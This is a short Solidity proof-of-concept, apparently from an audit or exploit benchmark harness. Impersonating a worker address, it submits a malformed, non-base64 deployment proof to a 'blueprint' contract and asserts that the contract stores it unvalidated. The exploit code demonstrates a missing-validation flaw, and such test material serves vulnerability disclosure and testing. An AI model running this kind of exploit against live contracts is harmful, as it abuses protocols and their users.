// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_196_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address worker = address(0xBEEF);
        _attacker(worker);
        _protocol(address(blueprint));

        bytes32 pid = keccak256("bloat-project");
        bytes32 requestID = blueprint.createProjectIDAndDeploymentRequest(
            pid, "proposal", "https://server"
        );

        vm.startPrank(worker);
        blueprint.submitDeploymentRequest(pid, requestID);
        string memory badProof = "!!!not-base64!!!";
        blueprint.submitProofOfDeployment(pid, requestID, badProof);
        vm.stopPrank();

        assertEq(
            blueprint.getDeploymentProof(requestID),
            badProof,
            "arbitrary unvalidated proof was not stored"
        );
    }
}
